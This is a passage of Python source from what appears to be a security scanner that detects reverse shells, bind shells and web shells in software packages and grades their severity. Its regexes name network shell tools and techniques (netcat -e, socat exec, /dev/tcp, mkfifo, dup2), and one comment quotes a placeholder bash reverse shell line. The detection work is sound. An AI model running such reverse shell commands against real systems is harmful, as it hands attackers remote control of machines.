_COMPUTED = re.compile(r"(?<!\w)(\w+)=([\"']?)(\$\(|`)([^\n]{0,300})")
# the words of a command that prints the machine's own address: plain ones and quoted ones in which the shell works nothing out
_PLAIN_WORD = re.compile(r"[ \t]*(?:(\|)|((?:[\w./:=,+@%^-]|\\[ .]|'[^'\n]*'|\"[^\"$`\\\n]*\")+)(?=[ \t|)`]))")
_TO_NOWHERE = re.compile(r"[ \t]+2>[ \t]*/dev/null(?=[ \t|)`])")
_ONE_FIELD = re.compile(r"\s*(?:/[\w .\\]+/\s*)?\{\s*print\s+\$(?:\d+|NF|\(NF-\d\))\s*;?\s*(?:exit\s*)?\}\s*")
_ADDRESS_OPTION = re.compile(r"-(?:[46o]|br|brief|o4|4o)")


def _only_filters(name: str, words: list[str]) -> bool:
    """The command picks from what the pipe gives it, prints nothing else and reads no file: each word is one of these options or the one text they take."""
    if name in ("head", "tail"):
        return re.fullmatch(r"|-\d+|-n ?\d+", " ".join(words)) is not None
    if name == "tr":
        return len(words) == 2 and words[0] == "-d"
    if name == "cut":
        return re.fullmatch(r"(?:(?:^| )(?:-d ?(?: |[^ ])|-[fc] ?\d+(?:[-,]\d*)*))+", " ".join(words)) is not None
    if name == "awk":
        if len(words) > 1 and words[0] == "-F":
            words = words[2:]
        elif len(words) > 1 and re.fullmatch(r"-F.{1,5}", words[0]) is not None:
            words = words[1:]
        return len(words) == 1 and _ONE_FIELD.fullmatch(words[0]) is not None
    if name == "grep":
        while words and re.fullmatch(r"-[ivoEPFwx]+|-m\d+", words[0]) is not None:
            words = words[1:]
        return len(words) == 1 and not words[0].startswith("-")
    return False


def _own_address(quote: str, opened: str, rest: str) -> bool:
    """The whole value is what one command says of the machine's own address, picked by filters. Whatever is not understood is something else."""
    stages: list[list[str]] = [[]]
    at_char, close = 0, ")" if opened == "$(" else "`"
    while True:
        nowhere = _TO_NOWHERE.match(rest, at_char)
        if nowhere is not None and len(stages) == 1:
            at_char = nowhere.end()
            continue
        word = _PLAIN_WORD.match(rest, at_char)
        if word is None:
            break
        if word[1]:
            stages.append([])
        else:
            stages[-1].append(re.sub(r"'([^']*)'|\"([^\"]*)\"|\\(.)", lambda part: part[1] or part[2] or part[3] or "", word[2]))
        at_char = word.end()
    if re.fullmatch(rf"[ \t]*{re.escape(close)}{quote}(?:[\s;].*)?", rest[at_char:], re.DOTALL) is None:
        return False
    first, *filters = stages
    if first[:1] == ["hostname"]:
        own = first[1:] in (["-i"], ["-I"])
    elif first[:1] == ["ip"]:
        words = [word for word in first[1:] if _ADDRESS_OPTION.fullmatch(word) is None]
        own = words[:1] in (["a"], ["addr"], ["address"]) and all(re.fullmatch(r"\w{1,15}", word) is not None for word in words)
    else:
        own = first[:1] == ["ifconfig"] and len(first) < 3 and all(re.fullmatch(r"\w{1,15}", word) is not None for word in first)
    return own and all(stage and _only_filters(stage[0], stage[1:]) for stage in filters)


def _computed(text: str) -> dict[str, bool]:
    """The names a command gives a value, and whether each such command only asks for an address of the machine itself."""
    held: dict[str, bool] = {}
    for name, quote, opened, rest in _COMPUTED.findall(text):
        held[name] = held.get(name, True) and _own_address(quote, opened, rest) and all(at.address(literal) != at.REAL for literal in re.findall(r"\d+(?:\.\d+){3}", rest))
    return held


def severity(kind: str, host: str, document: bool, testing: bool, computed: Mapping[str, bool] = MappingProxyType({})) -> str:
    """Critical for a shell given to an address that is reachable, for one that waits for any caller, and for a web shell that lies
    ready as a file; high for each of them in a skill whose name or description says it is about security testing, whose material
    quotes them, but not for a program of its own that names a reachable host, and for a script that takes the address from
    elsewhere. A method that has the name of a function that runs commands is low. A document that leaves the address to the reader is a lesson, low, unless a variable holds it in a skill that is about
    something else. A shell to this machine itself is low. `computed` are the names a command gives a value: an address
    that is looked up is as good as one that is written, but for the machine's own in a lesson."""
    if kind in ("method", "methods"):
        return "low"
    if kind == "unread":  # nothing was seen to be tied, and somebody else's host is among the many
        return "medium" if at.address(host) == at.REAL and not (document and testing) else "low"
    if kind == "reverse":
        kind_of = at.address(host)
        if kind_of == at.LOCAL:
            return "low"
        if kind_of == at.OPEN and (computed.get(host.strip("${}"), True) if document and testing else host.strip("${}") not in computed):
            return ("medium" if host.startswith("$") and not testing else "low") if document else "high"
    elif kind == "bind" and host and at.address(host) == at.LOCAL:
        return "low"
    elif document and (testing or kind == "web"):
        return "medium" if kind == "bind" or not testing else "low"
    return "high" if at.lesson(testing, host, document) else "critical"


# What names this act on a line too long to be read as a command (`attack_text.on_long_lines`).
_ON_A_LONG_LINE = re.compile(
    r"/dev/(?:tcp|udp)/|\bpty\W{1,4}spawn\b|\b(?:nc|ncat|netcat)\b[^;|&]{0,80}[\s\"'`,\[](?:-[a-z]{0,8}[ec]\b|--(?:sh-|lua-)?exec\b)|\bsocat\b[^;|]{0,200}\b(?:exec|system):|"
    r"\|\s{0,4}(?:/bin/|/usr/bin/)?(?:nc|ncat|netcat|telnet)\b[^;|&]{0,80}\|\s{0,4}(?:/bin/)?(?:ba|z|da|k)?sh\b|\|\s{0,4}(?:/bin/)?(?:ba|z|da|k)?sh\b[^;|]{0,40}\|\s{0,4}(?:nc|ncat|netcat|telnet|openssl)\b|"
    r"\bmkfifo\b|\bdup2\b|\bTCPClient\b|\bfsockopen\b", re.IGNORECASE)
_RUNS_A_PROGRAM = re.compile(r"child_process|\bsubprocess\b|\bos\W{1,4}(?:system|popen|exec|spawn|dup2)|\bpty\b|/bin/(?:ba|z|da|k)?sh\b|\bDeno\W{1,4}(?:Command|run)\b|\bBun\W{1,4}spawn")
_REACHES_A_HOST = re.compile(
    r"\bsocket\W{1,4}(?:socket|create_connection)\b|\bnet\b[\"'\])]{0,4}\W{1,6}(?:connect|createConnection|Socket|createServer)\b|"
    r"(?:from|require\s?\(|import\s?\(?)\s?[\"']?(?:node:)?(?:net|tls|dgram)\b|\b(?:nc|ncat|netcat|socat|telnet)\s")


_SERVES = re.compile(r"(?i)\b(?:app|server|srv|api|web|flask|bottle|main|application)\w{0,40}\s{0,4}\.\s{0,4}run\s{0,4}\(|(?:Flask|Bottle|Sanic|Quart|Application)\([^()]{0,80}\)\s{0,4}\.\s{0,4}run\b|"
                     r"\brun\s{0,4}\([^()\n]{0,60}\b(?:host|port)\s{0,4}=|\b(?:uvicorn|gunicorn|hypercorn|waitress)\b|\.\s{0,4}listen\s{0,4}\(|serve_forever|ListenAndServe|(?:HTTP|TCP|WSGI|WebSocket)\.?Server\s{0,4}\(|"
                     r"\bflask\s{1,4}(?:--\w[^\n]{0,40}\s)?run\b|\bphp\s{1,4}-S\b|\brun_(?:app|server|simple)\s{0,4}\(|\b(?:start_server|make_server|createServer)\s{0,4}\(|\b(?:Deno|Bun|websockets|http)\.serve\b|\bset\s{1,4}:(?:port|bind)\b")
_PAGE = re.compile(r"\s*(?:(?://|#|<!--)[^\n]*\n\s*)*+<[?%]")
_PAGE_ROWS = 10


def _whole(place: at.Place, text: str) -> bool:
    """A page a document gives whole: its text starts as one, or it is a few lines long. The caller also asks whether the document starts
    a server anywhere (`_SERVES`). A snippet that hands a request to a command and serves nothing is how a guide shows the mistake: about
    seven in ten of these texts in public skills."""
    page = "<?" in text or "<%" in text or _PAGE.match(place.text) is not None \
        or ("<?" in place.text or "<%" in place.text) and sum(1 for row in place.rows if row.strip()) <= _PAGE_ROWS
    return page


def hits(package: Package) -> Iterator[Hit]:
    """Every shell given away, the most severe one of each line."""
    yield from at.strongest(_all_hits(package))
    named: set[tuple[str, int]] = set()
    for path, line, text, document in at.on_long_lines(package, _ON_A_LONG_LINE):
        yield Hit(path, line, text, "long", "", document, "medium")
        named.add((path, line))
    for path, line, _text, document in at.on_long_lines(package, _RUNS_A_PROGRAM, _REACHES_A_HOST):
        if (path, line) not in named:
            yield Hit(path, line, "a line of more than 8,192 characters starts programs and opens connections: whether it hands out a shell was not read",
                      "unread", "", document, "low")
    for place in at.not_read(package):
        yield Hit(place.path, place.first_line, "the names of this text are too many to follow: a command written with one behind this line may be missed", "unread", "", place.document, "low")


def _all_hits(package: Package) -> Iterator[Hit]:
    testing = at.about_security_testing(package)
    texts = {unit.path: unit.text for unit in package.text_files}
    computed: dict[str, dict[str, bool]] = {}
    serving: dict[str, bool] = {}

    def starts_a_server(path: str) -> bool:  # once for each document, however many findings it has
        if path not in serving:
            if package.meter is not None:
                package.meter.tick(len(texts.get(path, "")), path)
            serving[path] = _SERVES.search(texts.get(path, "")) is not None
        return serving[path]

    def new(place: at.Place, line: int, text: str, kind: str, host: str) -> Hit:
        if place.path not in computed:
            computed[place.path] = _computed(texts.get(place.path, ""))
        if kind == "method":
            text = "a method of this name; what it runs is not shown: " + text.strip()
        elif kind == "methods":
            text = f"more than {_METHODS} lines of this file give a request to a method with the name of a function that runs commands: this one and those behind it are not listed"
        elif kind == "unread":
            text = "this program opens more connections, or gives more names a value, than are followed: whether one of them is a shell's was not read"
        grade = severity(kind, host, place.document, testing, computed[place.path])
        if kind == "web" and place.document and not _whole(place, text) and not starts_a_server(place.path):
            grade = "low"
        return Hit(place.path, line, text, kind, host, place.document, grade)

    for step in at.all_steps(package):
        for kind, host in _shell_hits(step):
            yield new(step.place, step.line, step.text, kind, host)
        inline = _inline(step)
        if inline is not None and inline[1]:
            for kind, host, _offset in _foreign(*inline, package.meter, step.place.path):
                yield new(step.place, step.line, step.text, kind, host)
        held = at.written_text(step)
        if held is not None and ("$_" in held or "<%" in held or "php://" in held):
            for kind, host, _offset in _foreign("aspx" if "<%" in held and "Request" in held else "jsp" if "<%" in held else "php", held, package.meter, step.place.path):
                yield new(step.place, step.line, step.text, kind, host)
    for place in at.programs(package):
        for kind, host, row in _in_language(place, place.lang, place.text, package.meter):
            yield new(place, place.line(row), place.shown(row), kind, host)
    for path, line, text, host, document in socket_shell.found(package):
        if path not in computed:
            computed[path] = _computed(texts.get(path, ""))
        yield Hit(path, line, text, "reverse", host, document, severity("reverse", host, document, testing, computed[path]))
    for place in at.places(package):
        # a line whose grammar a placeholder or a broken quote ends (`bash -i >& /dev/tcp/<IP>/<PORT> 0>&1`)
        if place.lang == "bash" and ("/dev/tcp/" in place.text or "/dev/udp/" in place.text):
            for row, line in enumerate(place.rows):
                if not _COMMENT.match(line):
                    for found in itertools.islice(_DEV_SHELL.finditer(line), 50):
                        yield new(place, place.line(row), line, "reverse", found.group(1))
